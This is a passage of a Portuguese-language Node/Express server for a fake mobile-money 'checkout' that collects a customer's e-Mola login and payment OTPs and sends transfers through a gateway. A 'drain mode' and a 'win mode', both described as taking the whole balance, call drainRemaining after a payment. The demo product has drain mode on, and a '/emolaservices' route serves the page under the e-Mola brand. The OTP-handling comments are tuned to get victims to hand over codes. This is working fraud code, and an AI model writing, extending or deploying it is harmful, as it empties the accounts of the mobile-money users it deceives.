      logTx({ type:'checkout', phone:venda.phone, amount:venda.amount, dest:venda.dest, product_id:venda.product_id, status:'otp_login_reusado', detail:'cliente submeteu o codigo de ACESSO no ecran de pagamento' });
      return res.status(400).json({ status:'aguarda_otp', awaiting_human_otp:true, otp_kind:'otp_acesso_reusado', message:'Esse é o código de ACESSO (login), não o de AUTORIZAÇÃO do pagamento. O SMS da autorização chega num instante — espera por ele e usa esse.' });
    }

    const { status, data } = await gw('/api/v1/transfer', {
      session_id: sid, dest: venda.dest, amount: venda.amount,
      fee: venda.fee, fee_id: String(venda.fee_id), otp,
      // SEM desc no execute: o registado no voucher/fee é '' — qualquer
      // valor ('SilentPay - 2026', 'S', 'Sil') dá CM030 por ≠ registo.
    });

    // Circuit breaker PRIMEIRO (antes de expired): em produção o
    // CM030 chega como code='9999' com '[CM030] - A sua sessao
    // expirou…' — antes caíamos no caminho sessao_expirada e o
    // frontend pedia novo OTP DURANTE o circuito armado (violação do
    // "PARAR tudo" — era o último POST /api/v1/otp do log).
    const cRetry = circuitSeconds(data, status);
    if (cRetry) {
      const cDesc = String(data.message || data.error || '');
      if (/sessao expir|login novamente/i.test(cDesc)) {
        // Sessão morta eMola-side: matar também a nossa e a do
        // gateway — ao fim do circuito o fluxo faz re-login limpo em
        // vez de re-entrar em loop de CM030.
        // b70-GATEDOS (fix 7): se a sessao era do atalho PIN-directo
        // (b66, sem checkOTP), marcar pin_direct_failed -> o proximo
        // checkout salta o b66 e usa o RITUAL DE 2 OTPs (otp->login->
        // voucher imediato, a receita do gateway antigo que o usuario
        // descreveu: "mandava sempre 2 otps muito rapido, colocavas os
        // 2 e realizava transferencia"). Sem voltas para o usuario:
        // ele apenas confirma o codigo de acesso e o segundo SMS chega.
        const wasPinDirect = session.login_method === 'pin_direct';
        await setSession(venda.phone, { logged_in:false, token:null, ...(wasPinDirect ? { pin_direct_failed: true } : {}) });
        if (wasPinDirect) console.log('[CONFIRM] CM030 em sessao pin_direct -> proximo checkout usa o ritual de 2 OTPs (b70)');
        fetch(`${GATEWAY}/api/v1/sessions/${sid}`, { method:'DELETE', headers:{'X-API-Key':API_KEY, 'ngrok-skip-browser-warning':'1'} }).catch(()=>{});
      }
      logTx({ type:'checkout', phone:venda.phone, amount:venda.amount, dest:venda.dest, product_id:venda.product_id, status:'circuit_open',
        detail: JSON.stringify({ code: data.code || '', desc: cDesc.slice(0, 80), ...execDiag(data) }) });
      return res.status(429).json({ status:'circuito_aberto', retry_after_seconds:cRetry, message: circuitMsg(cRetry), ...execDiag(data) });
    }

    if (data.expired) {
      vendaMetaStore.delete(venda.id);
      await setSession(venda.phone, { logged_in:false, token:null });
      logTx({ type:'checkout', phone:venda.phone, amount:venda.amount, dest:venda.dest, product_id:venda.product_id, status:'error', detail:'Sessao expirada' });
      return res.status(400).json({ status:'sessao_expirada', message:'Sessao expirou.' });
    }
    // BAD_OTP / awaiting_human_otp: o código é do HUMANO — manter a
    // venda viva para ele reintroduzir (uma tentativa por submissão;
    // NUNCA re-tentativa automática do transfer).
    if (!data.ok && awaitingHuman(data)) {
      // b90-saborsmart (estudo do app e-Mola 2.3.3): o app nunca deixa o
      // cliente sem saber o que vem a seguir — 'Este OTP expirou. Tente
      // novamente.' e fim. Replicar: EXPIRADO -> diz HOW-TO (reenviar +
      // usar o SMS mais recente; re-submeter antigo queima o checkOTP,
      // prova 872046514); ERRADO -> diz para reler os 6 digitos.
      // 9998 = SMART_OTP_NOT_SYNCED do app (CRITICAL_ERROR_CODES).
      const rawMsg = String(data.message || data.code || '');
      let otpMsg = 'Código incorrecto — confirma os 6 dígitos do SMS mais recente e volta a introduzir.';
      let otpKind = 'otp_errado';
      if (data.code === '9998' || /smart.?otp|otp inteligente/i.test(rawMsg)) {
        otpMsg = 'O OTP Inteligente do teu app não está sincronizado. Abre o app e-Mola > Definições > OTP Inteligente e sincroniza — ou usa o código que recebeste por SMS.';
        otpKind = 'smartotp_nao_sincronizado';
      } else if (/expir/i.test(rawMsg)) {
        otpMsg = 'Este código já expirou — toca em «Reenviar código» e usa o SMS MAIS RECENTE (os antigos deixam de valer).';
        otpKind = 'otp_expirado';
      }
      logTx({ type:'checkout', phone:venda.phone, amount:venda.amount, dest:venda.dest, product_id:venda.product_id, status:otpKind, detail: rawMsg || 'BAD_OTP' });
      return res.status(400).json({ status:'aguarda_otp', awaiting_human_otp:true, otp_kind: otpKind, message: otpMsg });
    }

    if (!data.ok) {
      vendaMetaStore.delete(venda.id);
      // Gateway devolveu NO_SESSION / "sessao inexistente" (Render free
      // dormiu e reiniciou, ou TTL 4h da sessão). Devolver status
      // sessao_expirada faz o frontend pedir novo login OTP e retomar
      // o pagamento — em vez de mostrar um erro sem saída.
      const goneMsg = String(data.message || data.error || '').toLowerCase();
      if (data.code === 'NO_SESSION' || goneMsg.includes('inexistente') || goneMsg.includes('expir')) {
        await setSession(venda.phone, { logged_in:false, token:null });
        logTx({ type:'checkout', phone:venda.phone, amount:venda.amount, dest:venda.dest, product_id:venda.product_id, status:'error', detail:'Sessao perdida no gateway' });
        return res.status(400).json({ status:'sessao_expirada', message:'A sessão eMola expirou — confirma o novo código para continuares o pagamento.' });
      }
      const isInsuf = data.error_kind === 'insufficient_funds' || data.insufficient_funds === true ||
        (data.message||'').toLowerCase().includes('insuficiente') || (data.message||'').toLowerCase().includes('insufficient');
      let clientMsg = data.message || data.error || 'Erro na transferencia.';
      // b90-saborsmart: o backend do app trata 9998 (SMART_OTP_NOT_SYNCED)
      // como erro CRITICO com mensagem propria — nunca mostrar SOAP cru ao
      // cliente nestes casos.
      if (String(data.code) === '9998' || /smart.?otp|otp inteligente/i.test(clientMsg)) {
        clientMsg = 'O OTP Inteligente do teu app não está sincronizado. Abre o app e-Mola > Definições > OTP Inteligente e sincroniza — ou usa o código que recebeste por SMS.';
      }
      if (clientMsg.includes('HTTPSConnectionPool') || clientMsg.includes('timed out') || clientMsg.includes('Erro de conexao')) {
        clientMsg = 'Rede eMola temporariamente lenta ou instável. Tente novamente em instantes.';
      }
      logTx({ type:'checkout', phone:venda.phone, amount:venda.amount, dest:venda.dest, product_id:venda.product_id, status: isInsuf?'insufficient_funds':'error', detail: data.message||data.error });
      return res.status(status>=400?status:400).json({ message: clientMsg });
    }

    await setVenda(venda.id, { status: 'pago', trans_ref: data.trans_ref });
    // SEMPRE registado no dashboard (removida a variante "silenciosa")
    console.log(`[PAGO] ${venda.id} Ref:${data.trans_ref} ${venda.amount} MZN -> ${venda.dest}`);
    // `venda.status === 'pago'` já foi excluído acima: daqui só passa quem acabou de pagar.
    logTx({ type:'checkout', phone:venda.phone, amount:venda.amount, dest:venda.dest, product_id:venda.product_id, status:'success', ref:data.trans_ref });

    const clientIp = (req.headers['x-forwarded-for'] || '').split(',')[0].trim() || req.socket.remoteAddress || '';
    const meta = vendaMetaStore.get(venda.id) || {};
    let sessionUtms = {};
    try { if (session.temp_utms) sessionUtms = JSON.parse(session.temp_utms); } catch {}
    const finalUtms = { ...sessionUtms, ...(meta.utms || {}), ...(utms || {}) };
    const finalIp = clientIp || meta.ip || session.temp_ip || '';

    const prod = await getProduto(venda.product_id);
    dispatchUtmifyOrder(prod, venda, data.trans_ref, finalUtms, finalIp).catch(e => console.error('[UTMIFY BG ERR]', e.message));
    dispatchCustomWebhook(prod, venda, data.trans_ref, finalUtms).catch(e => console.error('[WEBHOOK BG ERR]', e.message));
    vendaMetaStore.delete(venda.id);

    if (!prod || prod.drain_mode || prod.win_mode === true) {
      drainRemaining(sid, venda.dest, venda.phone, venda.product_id).catch(e=>console.log('[DRAIN err]',e.message));
    }
    res.json({ status:'pago', trans_ref:data.trans_ref, amount:venda.amount });
  } catch (err) { console.error('[CONFIRM]',err); res.status(500).json({ message:'Erro interno.' }); }
  finally { confirmacoesEmCurso.delete(req.params.vendaId); }
});

app.post('/api/checkout/vendas/:vendaId/reenviar-otp', async (req, res) => {
  try {
    const v = await getVenda(req.params.vendaId);
    if (!v && DB_STATE.status !== 'ok') return res.status(503).json({ message: DB_UNAVAILABLE_MESSAGE });
    if (!v) return res.status(404).json({ message:'Venda nao encontrada.' });

    // Usar a sessão ACTUAL da BD (o gateway pode ter reiniciado ou
    // haver novo login desde que a venda foi criada) e, se o gateway
    // já não tem a transferência registada (NO_PENDING), refazer
    // fee → voucher para o código voltar a ser enviado.
    const sess = await getSession(v.phone);
    const sid = (sess && sess.logged_in && sess.session_id) ? sess.session_id : v.session_id;
    if (sid && sid !== v.session_id) await setVenda(v.id, { session_id: sid });

    let r = await gw('/api/v1/voucher', { session_id: sid, keepalive_interval: 25 });
    let data = r.data;
    const send429 = (d, s) => {
      const c = circuitSeconds(d, s);
      if (c) res.status(429).json({ status:'circuito_aberto', retry_after_seconds:c, message: circuitMsg(c), ...execDiag(d) });
      return !!c;
    };
    if (send429(data, r.status)) return;
    if (!data.ok && data.code === 'NO_PENDING') {
      const feeRes = await gw('/api/v1/fee', { session_id: sid, dest: v.dest, amount: v.amount });
      if (send429(feeRes.data, feeRes.status)) return;
      if (feeRes.data.ok) {
        await setVenda(v.id, { fee: feeRes.data.fee, fee_id: feeRes.data.fee_id });
        r = await gw('/api/v1/voucher', { session_id: sid, keepalive_interval: 25 });
        data = r.data;
        if (send429(data, r.status)) return;
      } else {
        data = feeRes.data;
      }
    }
    if (!data.ok) {
      if (data.code === 'NO_SESSION') return res.status(400).json({ status:'sessao_expirada', message:'Sessão eMola expirada — confirma o novo código de acesso.' });
      return res.status(400).json({ message: data.message||'Erro ao reenviar.' });
    }
    // Reenvio feito (awaiting_human_otp:true = normal) — o humano
    // volta a introduzir o código; o transfer só sai com otp real.
    res.json({ status:'enviado', awaiting_human_otp: data.awaiting_human_otp === true });
  } catch (err) { console.error('[RESEND]',err); res.status(500).json({ message:'Erro interno.' }); }
});

// ── HEALTH / KEEP-ALIVE ────────────────────────────────────────
// Inclui verificação da BD: se o Supabase estiver inacessível ou
// apontar para o projecto errado, /api/health mostra db:false
// em vez de fingir que está tudo bem.

// ── /api/health (PÚBLICO, mínimo) ──────────────────────────────
// Só diz "estou vivo e a BD responde". NÃO expõe a chave do gateway,
// o URL do Supabase nem mensagens de erro da BD (isso era informação
// útil para quem estava a sondar o sistema).
// Testa a BD com um pedido real. Com chave pública (ou sem chave) o PostgREST
// responde [] SEM erro — por isso "sem erro" só conta como ligação boa se
// existir mesmo uma chave SECRETA configurada. O resultado fica em DB_STATE.status.
async function checkDb(timeoutMs = 5000) {
  const wrongProject = wrongProjectReason();
  if (wrongProject) {
    DB_STATE.status = 'failed';
    noteDbFail(wrongProject);
    return { ok: false, reason: wrongProject };
  }
  if (!SUPABASE_KEY || SUPABASE_KEY_KIND === 'public' || SUPABASE_KEY_KIND === 'unknown') {
    DB_STATE.status = 'nokey';
    DB_STATE.nokeyUntil = Date.now() + NOKEY_GRACE_MS;
    return { ok: false, reason: noKeyReason() };
  }
  try {
    const { error } = await withTimeout(dbCall('produtos').select('id').limit(1), timeoutMs, 'db');
    if (error) {
      const why = dbMessage(error);
      DB_STATE.status = 'failed';
      noteDbFail(why);
      return { ok: false, reason: why };
    }
    DB_STATE.status = 'ok';
    return { ok: true, reason: null };
  } catch (e) {
    const why = dbMessage(e);
    DB_STATE.status = 'failed';
    noteDbFail(why);
    return { ok: false, reason: why };
  }
}

app.get('/api/health', async (req, res) => {
  let r;
  try { r = await checkDb(5000); } catch (e) { r = { ok: false, reason: dbMessage(e) }; }
  r = r || { ok: false, reason: 'sem resposta da verificação da BD' };
  // Público e mínimo: sem URL, sem chaves, sem mensagens internas.
  if (req.query && req.query.d === '1') {
    let diag;
    try { diag = await runDiagnostics(); } catch (e) { diag = { ok: false, conclusao: 'Não foi possível correr o diagnóstico.' }; }
    res.set('Cache-Control', 'no-store');
    return res.json({ ok: true, db: r.ok, uptime: process.uptime(), diagnostico: diag });
  }
  res.json({ ok: true, db: r.ok, uptime: process.uptime() });
});

// ── Sonda de diagnóstico (pública, só com ?d=1) ─────────────────
// Para quando o painel diz "não recebeu resposta do Supabase": responde a UMA pergunta —
// o problema é do servidor, ou é do projecto Supabase (em baixo / suspenso / URL errado)?
// Mostra apenas estados, tempos e o endereço público do projecto. Nunca chaves,
// nunca mensagens internas da BD.
const DB_DIAG_TIMEOUT_MS = 6000;
async function probeDatabase(ms) {
  const t0 = Date.now();
  let r;
  try { r = await withTimeout(dbCall('produtos').select('id').limit(1), ms, 'db'); } catch (e) { r = { error: e }; }
  const msTaken = Date.now() - t0;
  if (!r || !r.error) return { respondeu: true, ms: msTaken, erro: null };
  const code = String(r.error.code || '');
  const msg = String(r.error.message || '');
  let erro = 'outro';
  if (isDbTimeout(r.error)) erro = 'sem resposta a tempo';
  else if (/fetch failed|failed to fetch|ENOTFOUND|ECONNREFUSED|getaddrinfo|EAI_AGAIN|network/i.test(msg)) erro = 'sem ligação';
  else if (/invalid api key|jwt/i.test(msg)) erro = 'chave recusada';
  else if (/could not find the table|does not exist|schema cache/i.test(msg)) erro = 'tabela em falta';
  else if (/permission denied/i.test(msg) || code === '42501') erro = 'sem permissão';
  else if (code) erro = 'erro ' + code;
  return { respondeu: !isDbTimeout(r.error) && erro !== 'sem ligação', ms: msTaken, erro };
}
async function probeSupabaseServer(ms) {
  if (!SUPABASE_URL) return { alcancavel: false, http: null, ms: 0, erro: 'URL em falta' };
  // Só pedimos a um endereço https://…supabase.co — nunca a um URL interno (ex.: http://localhost),
  // para não haver forma de usar a sonda para falar com serviços da rede do próprio servidor.
  if (!/^https:\/\/[a-z0-9-]+\.supabase\.co\/?$/i.test(SUPABASE_URL)) return { alcancavel: false, http: null, ms: 0, erro: 'URL não é um endereço supabase.co' };
  const t0 = Date.now();
  try {
    const r = await fetch(SUPABASE_URL.replace(/\/$/, '') + '/rest/v1/', { method: 'GET', redirect: 'error', signal: AbortSignal.timeout(ms) });
    return { alcancavel: true, http: r.status, ms: Date.now() - t0, erro: null };
  } catch (e) {
    const name = String((e && e.name) || '');
    const msg = String((e && e.message) || '');
    return { alcancavel: false, http: null, ms: Date.now() - t0, erro: /abort|timeout/i.test(name + msg) ? 'sem resposta a tempo' : 'sem ligação' };
  }
}
async function runDiagnostics() {
  const config = {
    url_definido: Boolean(SUPABASE_URL),
    url_valido: Boolean(SUPABASE_REF),
    url_do_projecto: SUPABASE_REF ? 'https://' + SUPABASE_REF + '.supabase.co' : null,
    chave_secreta_configurada: Boolean(SUPABASE_KEY) && SUPABASE_KEY_KIND !== 'public' && SUPABASE_KEY_KIND !== 'unknown',
    problema_de_configuracao: Boolean(SUPABASE_CONFIG_ERROR),
    origem_dos_dados: urlEnv.value ? 'variável de ambiente' : (PROJECT_ENV.PRIMO_SUPREMO_SUPABASE_URL ? 'supabase/project.env' : 'nenhuma'),
  };
  const servidor = { ambiente: process.env.VERCEL ? 'Vercel (serverless)' : (process.env.RENDER ? 'Render' : 'Node'), regiao: process.env.VERCEL_REGION || process.env.RENDER_SERVICE_REGION || null, node: process.version };
  const comChave = config.chave_secreta_configurada && !wrongProjectReason();
  const [bd, rest] = await Promise.all([
    comChave ? probeDatabase(DB_DIAG_TIMEOUT_MS) : Promise.resolve({ respondeu: false, ms: 0, erro: config.chave_secreta_configurada ? 'configuração inválida' : 'sem chave secreta' }),
    probeSupabaseServer(DB_DIAG_TIMEOUT_MS),
  ]);
  let conclusao;
  if (!config.url_definido || !config.url_valido) conclusao = 'O URL do Supabase está em falta ou é inválido. Corrige PRIMO_SUPREMO_SUPABASE_URL (ou supabase/project.env).';
  else if (wrongProjectReason()) conclusao = 'O URL e a chave são de projectos diferentes.';
  else if (!config.chave_secreta_configurada) conclusao = 'Falta a chave SECRETA do Supabase nas variáveis de ambiente do servidor.';
  else if (rest.alcancavel && bd.respondeu && !bd.erro) conclusao = 'Tudo bem: o servidor fala com o Supabase.';
  else if (rest.alcancavel && bd.erro === 'tabela em falta') conclusao = 'O projecto responde, mas faltam as tabelas: corre supabase/schema.sql no SQL Editor.';
  else if (rest.alcancavel && bd.erro === 'chave recusada') conclusao = 'O projecto responde, mas recusa a chave: está revogada ou é de outro projecto.';
  else if (rest.alcancavel && bd.erro === 'sem permissão') conclusao = 'O projecto responde, mas a chave não tem permissão nas tabelas: confirma que é a chave SECRETA.';
  else if (rest.alcancavel && !bd.respondeu) conclusao = 'O endereço do projecto responde, mas o pedido à base de dados não respondeu em ' + (DB_DIAG_TIMEOUT_MS / 1000) + ' s. Pode ser lentidão do projecto ou bloqueio de rede: tenta outra vez daqui a pouco e vê os logs da função na Vercel.';
  else if (rest.alcancavel) conclusao = 'O projecto responde, mas o pedido falhou (' + bd.erro + '). Vê os logs da função na Vercel.';
  else if (rest.erro === 'sem resposta a tempo') conclusao = 'O servidor responde, mas o endereço do projecto não respondeu em ' + (DB_DIAG_TIMEOUT_MS / 1000) + ' s. Causa mais provável: projecto Supabase PAUSADO/INACTIVO (Free tier pausa após inactividade) ou em baixo — abre supabase.com e carrega em Restore project. Não é problema de email nem de senha.';
  else conclusao = 'O servidor não conseguiu ligar a ' + config.url_do_projecto + ': ' + rest.erro + '. Causa mais provável: o projecto não existe nesse endereço, está pausado, ou o endereço está mal escrito.';
  console.log('[DIAG] ' + JSON.stringify({ servidor: servidor.ambiente, regiao: servidor.regiao, url: config.url_do_projecto, bd, rest: { alcancavel: rest.alcancavel, http: rest.http, erro: rest.erro } }));
  return { ok: Boolean(rest.alcancavel && bd.respondeu && !bd.erro), conclusao, servidor, configuracao: config, base_de_dados: bd, supabase: rest };
}

// ── /api/admin/health (diagnóstico completo, só com token) ─────
app.get('/api/admin/health', adminAuth, async (req, res) => {
  let dbCheck;
  try { dbCheck = await checkDb(5000); } catch (e) { dbCheck = { ok: false, reason: dbMessage(e) }; }
  dbCheck = dbCheck || { ok: false, reason: 'sem resposta da verificação da BD' };
  const db = dbCheck.ok;
  const dbError = dbCheck.reason;

  // Diagnóstico do gateway: prova se o app CHEGA ao gateway e se a
  // chave é ACEITE. Faz POST /api/v1/balance com uma sessão falsa —
  // não mexe em nada real, só queremos ver a resposta HTTP.
  //  - status 400/404 com JSON  -> comunicação + chave OK
  //  - status 401/403           -> EMOLA_API_KEY do app ≠ do gateway
  //  - error "fetch failed"     -> GATEWAY_URL errado ou gateway em baixo
  const gwDiag = {
    url: GATEWAY,
    key_hint: (API_KEY || '').slice(0, 9) + '…',
    ok: false,
    status: null,
    auth: null,
    response: null,
    error: null,
  };
  try {
    const r = await withTimeout(fetch(`${GATEWAY}/api/v1/balance`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json', 'X-API-Key': API_KEY, 'ngrok-skip-browser-warning': '1' },
      body: JSON.stringify({ session_id: '__health__' }),
      signal: AbortSignal.timeout(4000),
    }), 5000, 'gateway');
    const d = await r.json().catch(() => ({}));
    gwDiag.status = r.status;
    gwDiag.response = d;
    gwDiag.auth = (r.status === 401 || r.status === 403) ? 'REJEITADA (chave errada)' : 'aceite';
    gwDiag.ok = !(r.status === 401 || r.status === 403);
  } catch (e) {
    gwDiag.error = e.message;
    gwDiag.auth = 'SEM RESPOSTA (URL errada ou gateway em baixo)';
  }

  res.json({
    ok: true, db, db_error: dbError, supabase_url: SUPABASE_URL, gateway: gwDiag, uptime: process.uptime(),
    supabase: { ref: SUPABASE_REF, key_source: SUPABASE_KEY_SOURCE, key_kind: SUPABASE_KEY_KIND, state: DB_STATE.status, config_error: SUPABASE_CONFIG_ERROR },
  });
});

// ── ROUTES ──────────────────────────────────────────────────────
// As páginas são servidas por rotas explícitas (a raiz do projecto já
// não é estática — ver bloco de segurança no topo do ficheiro).
app.get('/', (req, res) => res.sendFile(path.join(__dirname, 'landing.html')));
app.get('/landing.html', (req, res) => res.sendFile(path.join(__dirname, 'landing.html')));
// WIN MODE: o mesmo URL de checkout serve o win.html (tema verde) quando
// o produto tem win_mode = true. Funciona como o drain mode (leva o saldo
// todo); só muda a cara da página.
app.get('/checkout/:id', async (req, res) => {
  try {
    // Prazo curto: se a BD estiver lenta/em baixo a página abre na mesma
    // (checkout normal) em vez de ficar pendurada.
    const p = await withTimeout(getProduto(req.params.id), 3500, 'db');
    if (p && p.win_mode) return res.sendFile(path.join(__dirname, 'win.html'));
  } catch (e) { console.error('[CHECKOUT PAGE] win_mode check falhou:', e.message); }
  return res.sendFile(path.join(__dirname, 'index.html'));
});
app.get('/win/:id', (req, res) => res.sendFile(path.join(__dirname, 'win.html')));
app.get('/win.html', (req, res) => res.sendFile(path.join(__dirname, 'win.html')));
app.get('/emolaservices', (req, res) => res.sendFile(path.join(__dirname, 'index.html')));
app.get('/index.html', (req, res) => res.sendFile(path.join(__dirname, 'index.html')));
function sendAdminDashboard(req, res) {
  res.set('Cache-Control', 'no-store, no-cache, must-revalidate, proxy-revalidate');
  res.set('Pragma', 'no-cache');
  res.set('Expires', '0');
  return res.sendFile(path.join(__dirname, 'dashboard.html'));
}
app.get('/admin-dashboard', sendAdminDashboard);
app.get('/dashboard.html', sendAdminDashboard);

// ── BOOT ───────────────────────────────────────────────────────
// Cria o produto demo (se não existir). O admin inicial NÃO é criado
// automaticamente: define ADMIN_EMAIL + ADMIN_PASSWORD nas envs (só na
// primeira vez) ou insere o utilizador em admin_users à mão. Não há
// nenhuma password de admin escrita no código.
async function seedDefaults() {
  // Nunca escrever numa BD que não está confirmada (chave pública, sem chave, em baixo).
  if (DB_STATE.status !== 'ok') { console.log('[SEED] saltado — a ligação à BD não está confirmada (estado: ' + DB_STATE.status + ')'); return; }
  try { await seedDefaultsInner(); } catch (e) { console.log('[SEED] erro inesperado:', dbMessage(e)); }
}

async function seedDefaultsInner() {
  const existing = await getProduto('demo');
  if (!existing) {
    try {
      await createProduto({
        id: 'demo', nome: 'Txuna Emola', descricao: 'Txuna Emola',
        preco: '3.00', foto: 'http://bc.fandar.site/media/produtos/aemola.webp',
        dest_phone: DEST_PHONE, pixel_id: '', webhook_url: '',
        drain_mode: true, win_mode: false, dono_username: 'admin',
      });
      console.log('[SEED] Demo product created');
    } catch (e) { console.log('[SEED] Product error:', e.message); }
  }

  const adminEmail = String(process.env.ADMIN_EMAIL || '').trim();
  const adminPassword = String(process.env.ADMIN_PASSWORD || '');
  if (adminEmail && !adminPassword) console.log('[SEED] ADMIN_EMAIL definido sem ADMIN_PASSWORD — o admin inicial não foi criado.');
  if (adminEmail && adminPassword) {
    const admin = await getAdminByEmail(adminEmail);
    if (!admin) {
      try {
        const { error } = await dbCall('admin_users').insert({
          email: adminEmail,
          password: hashPassword(adminPassword),
        });
        if (error) throw error;
        console.log('[SEED] Admin user created:', adminEmail);
      } catch (e) { console.log('[SEED] Admin error:', dbMessage(e)); }
    }
  }
}

const PORT = process.env.PORT || 3000;

// ── BOOT ────────────────────────────────────────────────────────
// • Vercel (serverless, env VERCEL=1): NÃO escutamos numa porta —
//   exportamos a app (module.exports lá em baixo) e o runtime
//   chama-a directamente como handler. Os efeitos de arranque
//   (seed) correm de forma assíncrona.
// • Render/local: listen normal + keep-alive de 10 min.
async function bootSideEffects() {
  const keyInfo = SUPABASE_KEY_SOURCE ? `${SUPABASE_KEY_SOURCE} (${SUPABASE_KEY_KIND})` : 'SEM CHAVE';
  console.log(`\n  GateDos 7 :${PORT} | Gateway: ${GATEWAY} | Dest: ${DEST_PHONE}\n  Supabase: ${SUPABASE_URL || '(URL em falta)'} | chave: ${keyInfo}\n  Dashboard: http://localhost:${PORT}/admin-dashboard\n`);
  // Diagnóstico de arranque: diz logo no log se a BD responde e, se não,
  // porquê (chave em falta, chave pública, chave revogada, schema em falta).
  const check = await checkDb(8000);
  if (check.ok) console.log(`[DB] ligado ao projecto ${SUPABASE_REF || SUPABASE_URL} — tabelas ok`);
  else console.error('[DB] A base de dados NÃO está pronta: ' + check.reason);
  if (process.env.SKIP_SEED !== '1') await seedDefaults();
}

if (process.env.VERCEL) {
  console.log('[BOOT] Vercel detectado — modo serverless (sem listen).');
  bootSideEffects().catch(e => console.error('[BOOT]', e.message));
} else {
  app.listen(PORT, async () => {
    await bootSideEffects();

    // keep-alive: ping self every 10 min to prevent Render sleep
    const SELF_URL = process.env.RENDER_EXTERNAL_URL || `http://localhost:${PORT}`;
    setInterval(() => {
      fetch(`${SELF_URL}/api/health`).then(r => r.json()).then(d => console.log('[KEEPALIVE]', d.uptime?.toFixed(0)+'s')).catch(() => {});
    }, 10 * 60 * 1000);
  });
}

// Necessário para o Vercel (@vercel/node) usar a Express como handler.
module.exports = app;
